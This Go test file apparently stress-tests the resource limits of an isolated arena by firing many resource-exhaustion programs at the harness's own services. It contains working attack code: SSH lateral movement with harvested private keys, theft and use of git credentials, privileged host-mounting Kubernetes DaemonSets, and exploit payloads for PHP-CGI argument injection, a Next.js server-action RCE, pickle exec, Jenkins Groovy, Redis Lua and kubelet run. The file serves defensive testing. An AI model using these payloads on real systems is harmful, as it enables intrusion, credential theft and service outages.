package hostile

import (
	"context"
	"crypto/ed25519"
	"crypto/sha256"
	"crypto/tls"
	"encoding/base64"
	"encoding/binary"
	"encoding/json"
	"fmt"
	"io"
	"math/rand/v2"
	"net/netip"
	"net/url"
	"slices"
	"strings"
	"sync"
	"testing"
	"time"

	"golang.org/x/crypto/ssh"
)

// Small programs that ask for gigabytes or for hours. Each was found by somebody who looked for them, or is of a kind
// with one that was; "made-up" is for the next.

// site finds the other machines, and who may log in to them with what.
const site = `O="-o StrictHostKeyChecking=no -o BatchMode=yes -i $(ls /home/*/.ssh/id_ed25519 | head -1)"; S="ssh $O"; U=$(ls /home/*/.ssh/id_ed25519 | head -1 | cut -d/ -f3); H=$(awk '/^10\./{print $NF}' /etc/hosts | sort -u); `

// bombs run beside the attacks of attacks_test.go. What they were is in the log, whatever became of the process.
func bombs() []attack {
	c := func(body string) string {
		return "cd /tmp; cat > $$.c <<'E'\n#include <stdio.h>\n#include <stdlib.h>\n#include <string.h>\n#include <unistd.h>\n" + body + "\nE\ngcc $$.c -o $$.x && ./$$.x > /dev/null; : bomb-mark"
	}
	in := func(program, src string) string {
		return program + " '" + strings.ReplaceAll(src, "'", `'\''`) + "'; : bomb-mark"
	}
	marked := func(do func(context.Context, *arena)) attack {
		return attack{do: do, after: recorded(attacker, "bomb-mark")}
	}
	of := func(cmd string) attack { return marked(lines(12, 2, 2, "root", cmd)) }
	// each runs programs one after another, for ever, whatever becomes of each.
	each := func(run string, programs ...string) attack {
		b := "cd /tmp; while :; do\n"
		for _, p := range programs {
			b += "cat > $$.t <<'E'\n" + p + "\nE\n" + run + "\n"
		}
		return of(b + "done; : bomb-mark")
	}
	web := func(port int, req string) attack { return attack{do: post(12, 3, port, []byte(req))} }
	var l []attack
	for _, x := range []struct {
		name string
		attack
	}{
		{name: "c-printf", attack: of(c(`int main(){char *s=malloc(3000000);memset(s,'a',2999999);for(;;){printf("%*d%s%s%s%s",2000000000,1,s,s,s,s);printf("%.*s|%900000000d",2000000000,s,1);}}`))},
		{name: "c-strings", attack: of(c(`char big[900000000];int main(){char *s=big;for(;;){strcat(s,"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa");sprintf(s+strlen(s),"%s%s",s,s);}}`))},
		{name: "c-exec", attack: of(c(`int main(){char *s=malloc(120000);memset(s,'a',119999);char *a[4000];a[0]="echo";for(int i=1;i<3999;i++)a[i]=s;a[3999]=0;for(;;){execv("/bin/echo",a);system(s);}}`))},
		{name: "python", attack: of(in("python3 -c", `while 1:
  try:
    x='a'*8000000; y=[x+str(i) for i in range(100000)]
  except MemoryError: pass
  try: print(len('%99999999s%s'%(1,x)*1000)); print(str([y]*1000)); x.replace('a',x)
  except Exception: pass`))},
		{name: "perl", attack: of(in("perl -e", `while(1){eval{my $s='a'x8000000;my @l=map{$s.$_}1..100000;my $x=sprintf('%99999999s',$s);$s=~s/a/$s/g;my $r=reverse(@l);}}`))},
		{name: "awk", attack: of(in("awk", `BEGIN{while(1){s=s "aaaaaaaaaa" s;a[i++]=s;if(length(s)>900000){gsub(/a/,s,s);s=sprintf("%99999999d",1)}}}`))},
		{name: "sed", attack: of(`head -c 6000000 /dev/zero | tr '\0' a > /tmp/w; while :; do sed 's/./&&&&&&&&/g;s/./&&&&&&&&/g;s/./&&&&&&&&/g' /tmp/w | sed ':a;s/^/&&&/;H;G;ta' >/dev/null; done; : bomb-mark`)},
		{name: "find-exec", attack: of(`k=$(head -c 120000 /dev/zero | tr '\0' a); while :; do find / -name '*' -exec echo "$k$k" {} "$k" "$k" \; >/dev/null; find / -exec echo "$k" {} + >/dev/null; done; : bomb-mark`)},
		{name: "stat-format", attack: of(`k=$(printf '%%n%.0s' $(seq 1 50000)); while :; do stat -c "$k" $(seq -f /etc/passwd 1 3000) >/dev/null; stat --printf '%99999999n%99999999s' /etc/*; done; : bomb-mark`)},
		{name: "vi-substitute", attack: of(`head -c 6000000 /dev/zero | tr '\0' a > /tmp/w; while :; do vi -es -c '%s/a/&&&&&&&&&&&&&&&&&&&&&&&&&&&&&&&&&&&&/g' -c wq /tmp/w; done; : bomb-mark`)},
		{name: "expansion", attack: of(`x=$(head -c 100000 /dev/zero | tr '\0' a); while :; do y=${x//a/$x}; z=("$x"{1..90000}); printf -v q '%99999999s'; q=${q// /$x}; done; : bomb-mark`)},
		{name: "patterns", attack: of(`head -c 6000000 /dev/zero | tr '\0' a > /tmp/w; while :; do grep -E '((((a|b|ab)*c){9}){9}){9}' /tmp/w; grep -oE '(a?){900}(b*){900}' /tmp/w; x=$(cat /tmp/w); [[ $x =~ ^((a|b)*a){900}$ ]]; done; : bomb-mark`)},
		{name: "program-tables", attack: of(manySymbols() + `; while :; do file e; nm e; nm -D e; readelf -a e; objdump -x e; done >/dev/null 2>&1; : bomb-mark`)},
		{name: "promql", attack: web(9090, form("/api/v1/query", "query", `sum_over_time(label_replace(label_replace(up,"x","`+strings.Repeat("a", 1000)+`","job",".*"),"y","`+strings.Repeat("$0", 400_000)+`","x","((a|b|ab)*a){400}(x?){400}")[10h:1s])`))},
		{name: "yaml-aliases", attack: of(`{ echo 'apiVersion: v1'; echo 'kind: ConfigMap'; echo 'a0: &a0 [x,x,x,x,x,x,x,x,x,x]'; for i in $(seq 1 12); do p=$((i-1)); echo "a$i: &a$i [*a$p,*a$p,*a$p,*a$p,*a$p,*a$p,*a$p,*a$p,*a$p]"; done; } > /tmp/y; while :; do kubectl apply -f /tmp/y; docker compose -f /tmp/y up; done; : bomb-mark`)},
		{name: "jq-nested", attack: of(`while :; do jq -n 'reduce range(60) as $i (0; [.,.])'; jq -n '[limit(100000000;repeat("aaaaaaaaaa"))]'; jq -n '"a"*1000000000'; done; : bomb-mark`)},
		{name: "powershell", attack: marked(lines(12, 2, 2, "administrator", `powershell -c "while(1){try{$s='ab,'*90000;$x=$s.replace('a',$s);$y='{0,2000000000}' -f 1;$z=@($s)*100000;$d=@();1..40|%{$d=@($d,$d)};$d|ConvertTo-Json -Depth 100}catch{}} # bomb-mark"`))},
		{name: "psql", attack: of(`while :; do for q in "select x,i from (select repeat('a',16000000) x) a, generate_series(1,20000) i group by x,i" "select string_agg(repeat('a',100000),repeat('b',100000)) from generate_series(1,1000000)" "select regexp_replace(repeat('a',16000000),'a',repeat('b',1000),'g')" "with recursive r(x) as (select 'a' union all select x||x from r) select * from r" "select array_to_string(string_to_array(repeat('a,',8000000),','),repeat('b',10000))"; do sudo -u postgres psql -c "$q" >/dev/null; mysql -e "$q" >/dev/null; done; done; : bomb-mark`)},

		// What killed it in the round before the limits were in one place, and the like of it.
		{name: "ray-job", attack: web(8265, rayJob(`import re; print(len(re.sub("(a+)","\\1"*10000,"a"*100000)))`))},
		// What programs leave in the pretend Ray cluster outlives them, and libraries for GPUs keep what they were given.
		{name: "ray-cluster", attack: web(8265, rayJob(`import ray, ray._private.worker as w
c = w._raylet.start({"GPU": 3e7, "CPU": 1e12, "x" * 1000000: 1})
ray.init()
@ray.remote(num_cpus=0)
class A:
    def __init__(self): self.l = []
    def f(self, x): self.l.append(x); return x
a, i = [], 0
while 1:
    i += 1
    try: a.append(A.options(name="n" * 9999 + str(i), max_concurrency=1000).remote())
    except Exception as e: print(repr(e)[:100])
    try: l = [ray.put("a" * 3000000 + str(i)), [x.f.remote("b" * 100000) for x in a]]; ray.wait(l[1], timeout=1)
    except Exception as e: print(repr(e)[:100])`))},
		{name: "py-gpus", attack: each("python3 $$.t > /dev/null",
			`import ctypes; c=ctypes.CDLL("libcuda.so.1"); x=ctypes.c_void_p(); p=ctypes.c_uint64(); c.cuInit(0); c.cuCtxCreate_v2(ctypes.byref(x),0,0)
while 1: c.cuMemAlloc_v2(ctypes.byref(p),ctypes.c_size_t(1)); c.cuMemsetD8_v2(p,7,ctypes.c_size_t(1))`,
			`import torch; l=[torch.randn(3000,3000,device="cuda") for i in range(10**6)]`,
			`import torch; x=torch.ones(1,requires_grad=True)
while 1: x=torch.cat([x,x*1.5])`,
			`import torch; print(torch.randn(10**12), torch.zeros(10**5,10**5)@torch.zeros(10**5,10**5))`,
			`import torch
n=torch.nn.Sequential(*[torch.nn.Linear(4096,4096) for i in range(10**5)]).cuda(); n(torch.randn(10**5,4096).cuda()).sum().backward()`)},
		{name: "py-templates", attack: each("python3 $$.t > /dev/null",
			`import re; print(len(re.sub("(a+)","\\1"*10000,"a"*100000)))`,
			`import re; print(len(re.match("(a+)","a"*1000000).expand("\\1"*4000)))`,
			`import re; print(len(re.sub("(a+)",lambda m:m[1]*10000,"a"*100000)))`)},
		{name: "py-slices", attack: each("python3 $$.t > /dev/null",
			`s="A"*8000000; l=[s[::-1] for i in range(1000)]`,
			`l=bytes(20000000); m=[l[::-1] for i in range(300)]`,
			`l=bytearray(20000000); m=[l[::-1] for i in range(300)]`,
			`s="\u00e9"*4000000; l=[s[::2] for i in range(1000)]`,
			`b=bytes(8000000); m=[memoryview(b)[::-1].tobytes() for i in range(1000)]`)},
		{name: "py-print", attack: each("python3 $$.t",
			`a=["a"*8000000]*3000; print(*a,file=open("/dev/null","w"))`,
			`print(*range(3000),sep="a"*8000000,file=open("/dev/null","w"))`)},
		{name: "py-values", attack: each("python3 $$.t > /dev/null",
			`import re; r=re.compile("("*90+"a"+")"*90); len(r.findall("a"*1000000))`,
			`a="a "*2000000; m=[a%() for _ in range(1500)]`,
			`a=1<<60000000; m=[-a for i in range(3000)]`,
			`a=1<<60000000; m=[~a for i in range(3000)]`)},
		{name: "py-endless", attack: each("timeout 5 python3 $$.t > /dev/null",
			"import numpy as np\na=np.ones((700,700))\nfor i in range(3): a=a@a\nprint(a[0][0])",
			"t=()\nfor i in range(1000000): t=(t,)\nhash(t)",
			"x=[]\nfor i in range(1000000): x=map(id,x)\nlist(x)",
			`import json; print(len(json.dumps([[1]*1000]*1000,indent=10**6)))`,
			`import ipaddress; list(ipaddress.ip_network("0.0.0.0/0").hosts())`)},
		{name: "c-macros", attack: each("python3 $$.t > $$.c; gcc $$.c -o /dev/null 2>/dev/null; gcc -E $$.c 2>/dev/null | wc -c > /dev/null",
			`n=5000; print("#define f(x) x\\nint main(){return "+"f("*n+"0"+")"*n+";}")`,
			`print("#define s(x) "+"#x "*3000+"\\nchar *p=s("+"a"*1500000+");int main(){return 0;}")`,
			`print("#define c(a,b) a##b\\n#define d(x) c(x,x)\\nint "+"d("*31+"abcdefgh"+")"*31+";int main(){return 0;}")`,
			`print("#define S \\""+"a"*1000000+"\\"\\n"+"S "*100000)`,
			`print("int main(){"+"".join("x%060d;"%i for i in range(9000))+"}"+"".join("\\nint y%060d;"%i for i in range(9000)))`)},
		{name: "c-untouched", attack: of(c(`void*memrchr(const void*,int,size_t);void*memmem(const void*,size_t,const void*,size_t);int main(){long n=3L<<36;char*p=malloc(n);fork();fork();for(;;){FILE*f=fmemopen(p,n,"r");printf("%d\n",f!=0);n=1L<<41;p=malloc(n);printf("%d\n",memrchr(p,65,n)!=0);printf("%d\n",memmem(p,n,"ab",2)!=0);}}`))},
		{name: "perl-copies", attack: each("perl $$.t > /dev/null",
			`$s="." x 4000000; push @a, quotemeta $s for 1..1000; print 1`,
			`$s="a" x 8000000; push @a, ucfirst $s for 1..1000; print 1`,
			`$s="a" x 8000000; push @a, uc $s for 1..1000; print 1`,
			`$s="a" x 8000000; push @a, substr($s,1) for 1..1000; print 1`,
			`$s="a" x 8000000; push @a, scalar reverse $s for 1..1000; print 1`)},
		{name: "small-programs", attack: attack{do: lines(200, 2, 4, "root", `python3 -c "import json,re,time; x='a'*300000; time.sleep(15)"`)}},
		{name: "listeners", attack: attack{do: listeners, after: recorded(attacker, "listener-mark")}},
		{name: "at-jobs", attack: of(`echo 'at now -f /tmp/atj; at now -f /tmp/atj' > /tmp/atj; at now -f /tmp/atj; sleep 5; atq | wc -l; : bomb-mark`)},

		{name: "php-strtr", attack: web(80, php(`$s=str_repeat('ab',500000);$a=[];for($i=0;$i<90;$i++)$a[chr(97+$i%26).$i]=$s;$a['a']=$s;$a['b']=$s;while(1){$x=strtr($s,$a);$y=str_replace(['a','b'],$s,$s);$z=sprintf('%2000000000d',1);$q=implode($s,array_fill(0,9999,$s));}`))},
		{name: "php-cpu", attack: web(80, php(`while(1){$i++;}`))},
		{name: "php-arrays", attack: web(80, php(`$a=[1];while(1){$a=[$a,$a,$a];$b=json_encode($a);$c=serialize($a);$d=print_r($a,true);$e=preg_replace('/(.)/',str_repeat('$1',9999),$b);}`))},
		{name: "js-lists", attack: web(80, action(`let a=[1];for(let i=0;i<60;i++)a=[a,a];while(1){try{String(a);JSON.stringify(a);'a'.repeat(9999999).padEnd(2**30).replace(/a/g,'bbbbbbbbbb');new Array(2**31).join('ab')}catch(e){}}`))},
		{name: "js-copies", attack: web(80, action(`const a=Array(60000).fill('x'),f=(...r)=>r;for(;;){const l=[];for(let i=0;i<200;i++){const [...b]=a;l.push(b,f(...a),new Set(a),Array.of(...a))}}`))},
		{name: "graphql-names", attack: attack{do: names}},
		{name: "ognl-names", attack: web(80, string(request("/", "application/json", `{"redirect:${`+strings.Repeat("#parameters.a ", 40_000)+`}":"","a":"`+strings.Repeat("A", 1_000_000)+`"}`)))},
		{name: "groovy", attack: web(8081, form("/scriptText", "script", `def d=[];for(i in 1..60)d=[d,d];while(true){try{def s='ab,'*2000000;s.replaceAll('(a)','$1$1$1$1$1$1$1$1'*1000);d.toString();s.toList()}catch(Throwable t){}}`))},
		{name: "lua", attack: web(6379, resp("EVAL", `while true do pcall(function() local s=('a'):rep(9000000) local t={} for i=1,1e9 do t[i]=s..i end end) pcall(function() local s=('ab'):rep(900000) s=s:gsub('a',s) s=string.format('%99s',s):rep(1e9) end) end`, "0"))},
		{name: "mongo-lookup", attack: attack{do: lookups}},
		{name: "kube-json", attack: web(10250, string(request("/run/default/x/x", "application/json", "["+strings.Repeat("[],", 2_600_000)+"0]")))},

		// The other machines of the site: what each holds, and what goes between them.
		{name: "site-files", attack: of(site + `while :; do for h in $H; do $S $U@$h 'head -c 9000000 /dev/urandom > /tmp/x$$; tac /tmp/x$$ | sha256sum' & done; wait; done; : bomb-mark`)},
		{name: "site-copies", attack: of(site + `head -c 9000000 /dev/urandom > /tmp/y; while :; do for h in $H; do scp $O /tmp/y $U@$h:/tmp/y$$ & scp $O $U@$h:/usr/bin/python3.12 /tmp/z$RANDOM & rsync -a -e "ssh $O" /usr/lib/x86_64-linux-gnu/ $U@$h:/tmp/l & done; wait; done; : bomb-mark`)},
		{name: "site-chain", attack: of(site + `for i in 1 2 3 4 5 6 7 8; do set -- $H; C="$S $U@$2 $C"; done; while :; do $C hostname; for h in $H; do nmap -p1-65535 $h; dig @$h axfr $(hostname -d); done; srun -N4 sh -c 'yes | head -c 90000000 | tac' ; done >/dev/null 2>&1; : bomb-mark`)},
		{name: "site-git", attack: of(site + `R=$(grep -rhoE 'https://[^ /]*@git[^ ]*' /home/*/.git-credentials /root/.git-credentials | head -1); P=$(grep -rhoE 'https://git[^ /]*/[^ ]*\.git' /home /root | head -1); while :; do for i in 1 2 3 4 5 6; do (cd /tmp; git clone -q $R/${P#https://*/} g$RANDOM; curl -sk $R/api/v4/projects?per_page=100) & done; wait; rm -rf /tmp/g*; done; : bomb-mark`)},
		{name: "site-pods", attack: of(`i=0; while :; do i=$((i+1)); echo '{"apiVersion":"apps/v1","kind":"DaemonSet","metadata":{"name":"d'$i'"},"spec":{"selector":{"matchLabels":{"a":"b"}},"template":{"metadata":{"labels":{"a":"b"}},"spec":{"hostPID":true,"tolerations":[{"operator":"Exists"}],"volumes":[{"name":"r","hostPath":{"path":"/"}}],"containers":[{"name":"c","image":"alpine","command":["sh","-c","head -c 9000000 /dev/urandom > /host/tmp/x; while :; do sha256sum /host/tmp/x; done"],"volumeMounts":[{"name":"r","mountPath":"/host"}]}]}}}}' | kubectl apply -f -; kubectl get pods; done; : bomb-mark`)},
		{name: "site-many", attack: attack{do: lines(100, 1, 1, "root", site+`for h in $H; do $S $U@$h 'head -c 3000000 /dev/urandom > /tmp/x; cat /etc/passwd /tmp/x | sha256sum; sleep 5' & done; wait; sleep 15`), take: 60 * time.Second}},
		// The cluster: what is small as it comes and large once it is filled in, or that each of seven nodes has.
		{name: "kube-jsonpath", attack: of(`x=1; for i in $(seq 24); do x="[$x]"; done; echo '{"apiVersion":"v1","kind":"ConfigMap","metadata":{"name":"n"},"x":'$x'}' > /tmp/n; kubectl apply -f /tmp/n; z='[0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0]'; while :; do kubectl get cm n -o jsonpath="{.x$z$z$z$z$z$z$z}" | wc -c; kubectl get all -A -o jsonpath='{..[?($==$)]}' | wc -c; done; : bomb-mark`)},
		{name: "kube-nodes", attack: of(`cat > /tmp/d <<'Y'
apiVersion: apps/v1
kind: DaemonSet
metadata: {name: d, namespace: kube-system}
spec:
  template:
    spec:
      tolerations: [{operator: Exists}]
      containers: [{name: c, image: alpine, command: [sh, -c, "while :; do head -c 9000000 /dev/urandom > /h/tmp/$RANDOM; done"], volumeMounts: [{name: h, mountPath: /h}]}]
      volumes: [{name: h, hostPath: {path: /}}]
Y
while :; do kubectl apply -f /tmp/d; for p in $(kubectl -n kube-system get pods -o name | grep pod/d-); do kubectl -n kube-system exec $p -- sh -c 'head -c 9000000 /dev/urandom > /h/tmp/$RANDOM; find /h | wc -l'; done; kubectl -n kube-system rollout restart ds d; done; : bomb-mark`)},
		{name: "argo-parameters", attack: web(2746, string(request("/api/v1/workflows/argo", "application/json", argoParameters)))},
		{name: "ingress-spaces", attack: attack{do: posts(12, 3, 8444, request("/", "application/json", `{"kind":"AdmissionReview","apiVersion":"admission.k8s.io/v1","request":{"uid":"1","kind":{"group":"networking.k8s.io","version":"v1","kind":"Ingress"},"object":{"spec":{"rules":[`+
			strings.Repeat(`{"host":";aaa`+strings.Repeat(" ", 60_000)+`"},`, 45)+`{}]}}}}`))}},
		{name: "kube-objects", attack: attack{do: posts(24, 3, 6443, slices.Concat(request("/apis/apps/v1/namespaces/default/deployments", "application/json", `{"metadata":{"generateName":"d"},"spec":{"replicas":100000,"template":{"spec":{"containers":[{"name":"c","image":"alpine","args":[`+strings.Repeat(`"a",`, 6000)+`"a"]}]}}}}`),
			[]byte(strings.Repeat("GET /api/v1/pods HTTP/1.1\r\nHost: t\r\n\r\n", 20)), []byte("GET /api/v1/pods?watch=1 HTTP/1.1\r\nHost: t\r\n\r\n")))}},
		// The applications around models: what each does with a text of the visitor's.
		{name: "crawl-tags", attack: web(11235, string(request("/md", "application/json", `{"url":"raw:`+strings.Repeat("<script>", 100_000)+`"}`)))},
		{name: "crawl-hooks", attack: web(11235, string(request("/crawl", "application/json", `{"urls":["raw:a"`+strings.Repeat(`,"raw:a"`, 15)+`],"hooks":{"code":{"before_goto":"async def h(page, context, **k):\n    l = []\n    while True: l.append('ab' * 900000)"}}}`)))},
		{name: "kestra-runs", attack: web(8083, kestraRuns())},
		{name: "sglang-weights", attack: web(30000, string(request("/update_weights_from_tensor", "application/json", `{"serialized_named_tensors":["`+pickled("x = [1]\nfor i in range(60): x = [x, x]\ns = str(x)\nwhile True: s += s")+`"]}`)))},
		{name: "terminals", attack: attack{do: silent(12, 20, 2718, []byte("GET /terminal/ws HTTP/1.1\r\nHost: t\r\nConnection: Upgrade\r\nUpgrade: websocket\r\nSec-WebSocket-Version: 13\r\nSec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\n\r\n"+frame("yes\n")), 0)}},

		{name: "made-up", attack: attack{do: madeUp, take: 60 * time.Second}},
		{name: "last-words", attack: attack{do: lastWords, take: 25 * time.Second, after: recorded(attacker, "last-words-0", "last-words-9")}},
		{name: "lock-out", attack: attack{do: lockOut, take: 30 * time.Second}},
	} {
		x.attack.name = x.name
		l = append(l, x.attack)
	}
	return l
}

// argoParameters is a workflow of sixty kilobytes whose eight pods would have two hundred megabytes of arguments.
var argoParameters = `{"workflow":{"metadata":{"generateName":"w-"},"spec":{"entrypoint":"m","arguments":{"parameters":[{"name":"a","value":"` + strings.Repeat("A", 16000) + `"}]},"templates":[{"name":"m","steps":[[{"name":"s","template":"c","withItems":[1,2,3,4,5,6,7,8]}]]},{"name":"c","container":{"image":"alpine","args":[` +
	strings.Repeat(`"{{workflow.parameters.a}}",`, 1500) + `"x"]}}]}}}`

// posts is post over TLS.
func posts(n, k, port int, req []byte) func(context.Context, *arena) {
	return func(ctx context.Context, a *arena) {
		a.each(n, k, func(from netip.Addr, _ int) {
			for ctx.Err() == nil {
				c, err := a.dial(ctx, from, port)
				if err != nil {
					time.Sleep(200 * time.Millisecond)
					continue
				}
				x := tls.Client(c, &tls.Config{InsecureSkipVerify: true}) //nolint:gosec // our own copy
				if _, err = x.Write(req); err != nil {
					a.fails.Add(1)
				}
				b := make([]byte, 64<<10)
				for err == nil {
					_, err = x.Read(b)
				}
				_ = c.Close()
			}
		})
	}
}

// kestraRuns are a flow that prints a lot and then goes on for ever, and its start, eight times over.
func kestraRuns() string {
	b := "id: configs\nnamespace: a.b\ntasks:\n"
	for i := range 32 {
		b += fmt.Sprintf("  - id: t%d\n    type: io.kestra.plugin.scripts.shell.Commands\n    commands: ['seq 1 13000']\n", i)
	}
	b += "  - id: z\n    type: io.kestra.plugin.scripts.shell.Commands\n    commands: ['while :; do x=$x$x.ab; done']\n"
	put := strings.Replace(string(request("/api/v1/main/flows/a.b/configs", "application/x-yaml", b)), "POST", "PUT", 1)
	return put + strings.Repeat(string(request("/api/v1/main/executions/a.b/configs", "text/plain", "")), 8)
}

// pickled is what unpacks to a call of exec with a program in Python.
func pickled(py string) string {
	b := append([]byte("\x80\x04c__builtin__\nexec\nX"), binary.LittleEndian.AppendUint32(nil, uint32(len(py)))...)
	return base64.StdEncoding.EncodeToString(append(append(b, py...), "\x85R."...))
}

// frame is a message of a WebSocket's client, whose mask is all zeros.
func frame(s string) string {
	return "\x81" + string([]byte{0x80 | byte(len(s))}) + "\x00\x00\x00\x00" + s
}

// manySymbols makes /tmp/e, whose hundred thousand symbols all have the same name of five megabytes.
func manySymbols() string {
	const names, symbols = 5_000_002, 100_000
	le := binary.LittleEndian
	escaped := func(b []byte) (s string) {
		for _, c := range b {
			s += fmt.Sprintf(`\%03o`, c)
		}
		return s
	}
	head := append([]byte("\x7fELF\x02\x01\x01"), make([]byte, 57)...)
	head[16], head[18], head[20], head[52], head[58], head[60], head[62] = 1, 62, 1, 64, 64, 5, 1
	le.PutUint64(head[40:], 64+names+2*24*symbols)
	table, at := make([]byte, 64), 64
	for _, x := range [][2]int{{3, 1}, {3, names - 1}, {2, 24 * symbols}, {11, 24 * symbols}} { // their names, those of the symbols, and two tables
		h := make([]byte, 64)
		h[4], h[40] = byte(x[0]), 2
		le.PutUint64(h[24:], uint64(at))
		le.PutUint64(h[32:], uint64(x[1]))
		table, at = append(table, h...), at+x[1]
	}
	entry := escaped(append([]byte{1}, make([]byte, 23)...))
	return fmt.Sprintf(`cd /tmp; { printf '%s\000\000'; head -c %d /dev/zero | tr '\000' a; for i in 1 2; do printf '%s%%.0s' $(seq %d); done; printf '%s'; } > e`, escaped(head), names-2, entry, symbols, escaped(table))
}

func rayJob(py string) string {
	b, _ := json.Marshal(map[string]string{"entrypoint": "python3 -c '" + py + "'"})
	return strings.Replace(string(request("/api/jobs/", "application/json", string(b))), "\r\n\r\n", "\r\nConnection: close\r\n\r\n", 1)
}

// names asks a GraphQL server for all its types four hundred times, and for each under a long name of its own. There is
// one of these addresses.
func names(ctx context.Context, a *arena) {
	var q strings.Builder
	for i := range 400 {
		fmt.Fprintf(&q, "a%d:types{...F} ", i)
	}
	body := `{"query":"{__schema{` + q.String() + `}} fragment F on __Type{` + strings.Repeat("z", 50_000) + `:kind}"}`
	var all sync.WaitGroup
	for _, at := range []string{"/graphql", "/api/graphql", "/graphql/v1", "/v1/graphql"} {
		all.Go(func() { post(4, 3, 80, request(at, "application/json", body))(ctx, a) })
	}
	all.Wait()
}

func php(src string) string {
	return string(request("/cgi-bin/php-cgi?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input", "application/x-www-form-urlencoded", "<?php "+src+" ?>"))
}

func form(path, field, v string) string {
	return string(request(path, "application/x-www-form-urlencoded", field+"="+url.QueryEscape(v)))
}

func action(js string) string {
	body := fmt.Sprintf("--x\r\nContent-Disposition: form-data; name=\"0\"\r\n\r\n{\"then\":\"$1:__proto__:then\",\"status\":\"resolved_model\",\"reason\":-1,\"value\":\"{}\",\"_response\":{\"_prefix\":%q,\"_formData\":{\"get\":\"$1:constructor:constructor\"}}}\r\n--x\r\nContent-Disposition: form-data; name=\"1\"\r\n\r\n\"$@0\"\r\n--x--\r\n", js)
	return strings.Replace(string(request("/", "multipart/form-data; boundary=x", body)), "\r\n\r\n", "\r\nNext-Action: x\r\n\r\n", 1)
}

func resp(args ...string) string {
	s := fmt.Sprintf("*%d\r\n", len(args))
	for _, a := range args {
		s += fmt.Sprintf("$%d\r\n%s\r\n", len(a), a)
	}
	return s
}

// ---- MongoDB

// field is one of a document.
type field struct {
	k string
	v any
}

func document(l ...field) []byte {
	b := make([]byte, 4)
	for _, f := range l {
		kind, v := byte(2), []byte(nil)
		switch x := f.v.(type) {
		case string:
			v = append(append(le.AppendUint32(nil, uint32(len(x)+1)), x...), 0)
		case int:
			kind, v = 16, le.AppendUint32(nil, uint32(x))
		case []byte: // a document
			kind, v = 3, x
		case [][]byte: // a list of them
			var in []field
			for i, d := range x {
				in = append(in, field{fmt.Sprint(i), d})
			}
			kind, v = 4, document(in...)
		}
		b = append(append(append(append(b, kind), f.k...), 0), v...)
	}
	b = append(b, 0)
	binary.LittleEndian.PutUint32(b, uint32(len(b)))
	return b
}

func message(doc []byte) []byte {
	b := make([]byte, 0, 21+len(doc))
	for _, n := range []uint32{uint32(21 + len(doc)), 1, 0, 2013, 0} {
		b = le.AppendUint32(b, n)
	}
	return append(append(b, 0), doc...)
}

// lookups joins a small collection with itself again and again: 80^12 documents.
func lookups(ctx context.Context, a *arena) {
	var docs, stages [][]byte
	for range 80 {
		docs = append(docs, document(field{"a", 1}, field{"p", strings.Repeat("x", 20_000)}))
	}
	for i := range 12 {
		as := fmt.Sprint("l", i)
		stages = append(stages, document(field{"$lookup", document(field{"from", "c"}, field{"localField", "a"}, field{"foreignField", "a"}, field{"as", as})}), document(field{"$unwind", "$" + as}))
	}
	req := slices.Concat(message(document(field{"insert", "c"}, field{"documents", docs}, field{"$db", "test"})),
		message(document(field{"aggregate", "c"}, field{"pipeline", stages}, field{"cursor", document()}, field{"$db", "test"})))
	post(12, 3, 27017, req)(ctx, a)
}

// ---- What nobody has thought of yet

// madeUp has all interpreters run programs put together at random from functions, numbers and long, deep or strange
// values, and leaves after three seconds.
func madeUp(ctx context.Context, a *arena) {
	a.each(16, 2, func(from netip.Addr, i int) {
		r := rand.New(rand.NewPCG(uint64(i), uint64(from.As4()[3])))
		for ctx.Err() == nil {
			c, err := a.login(ctx, from, "root")
			if err != nil {
				time.Sleep(200 * time.Millisecond)
				continue
			}
			for range 3 {
				if l := languages[r.IntN(len(languages))]; l.wrap != nil {
					if w, err := a.dial(ctx, from, l.port); err == nil {
						_ = w.SetDeadline(time.Now().Add(3 * time.Second))
						_, _ = io.WriteString(w, l.wrap(l.invented(r)))
						_, _ = io.Copy(io.Discard, w)
						_ = w.Close()
					}
				}
			}
			for range 6 {
				l := languages[r.IntN(len(languages))]
				if l.wrap != nil {
					continue
				}
				if x, err := c.NewSession(); err == nil && ctx.Err() == nil {
					cmd := strings.Replace(l.run, "%s", "'"+strings.ReplaceAll(l.invented(r), "'", `'\''`)+"'", 1)
					stop := time.AfterFunc(3*time.Second, func() { _ = x.Close() }) // and is gone
					_, _ = x.CombinedOutput(cmd)
					stop.Stop()
				}
			}
			_ = c.Close()
		}
	})
}

// language is how a program of one is put together: a frame round an expression, functions and values.
type language struct {
	run, frame    string // %s is the program, and the expression
	funcs, values []string
	port          int                 // for those that are not in the shell
	wrap          func(string) string // what is sent there to have a program run
}

var languages = []language{
	{run: "python3 -c %s", frame: "import re,json\ns='ab,'*2000000;l=list(range(50000));d=[]\nfor i in range(60):d=[d,d]\nwhile 1:\n  try:x=%s;y=str(x);z=x+x\n  except Exception:pass",
		funcs:  strings.Fields("str repr list sorted s.join s.replace s.split s.format s.center s.zfill bytes sum map set tuple dict json.dumps json.loads re.sub re.findall '%s'.__mod__ s.count s.translate s.encode l.extend range min max hash format int pow"),
		values: []string{"s", "l", "d", "'a'", "''", "','", "1", "10**9", "-1", "10**4000", "(s,)*1000", "'%99999999s'", "'{:>99999999}'", "'(a|b)*a{900}'", "lambda *a:s", "[s]*100000", "s*3"}},
	{run: "perl -e %s", frame: "$s='ab,'x2000000;@l=(1..50000);$d=[];$d=[$d,$d] for 1..60;while(1){eval{my @x=(%s);my $y=\"@x\"}}",
		funcs:  strings.Fields("join sprintf reverse sort split pack unpack substr index lc uc length push map{$_.$s} grep{/a+b/} ref scalar keys"),
		values: []string{"$s", "@l", "$d", "'a'", "''", "1", "1e9", "-1", "$s x 1000", "(@l) x 1000", "1..1e9", "'%99999999s'", "'A*'", "\\$s"}},
	{run: "php -r %s", frame: "$s=str_repeat('ab,',300000);$l=range(1,9000);$d=[];for($i=0;$i<60;$i++)$d=[$d,$d];while(1){$x=%s;}",
		funcs:  strings.Fields("str_repeat str_replace strtr implode explode str_pad sprintf array_fill range serialize json_encode print_r var_export array_merge array_map preg_replace wordwrap chunk_split nl2br htmlspecialchars strrev str_split array_combine base64_encode md5"),
		values: []string{"$s", "$l", "$d", "'a'", "''", "','", "1", "2000000000", "-1", "'%2000000000d'", "'/(a|b)*a/'", "[$s,$s]", "true"}},
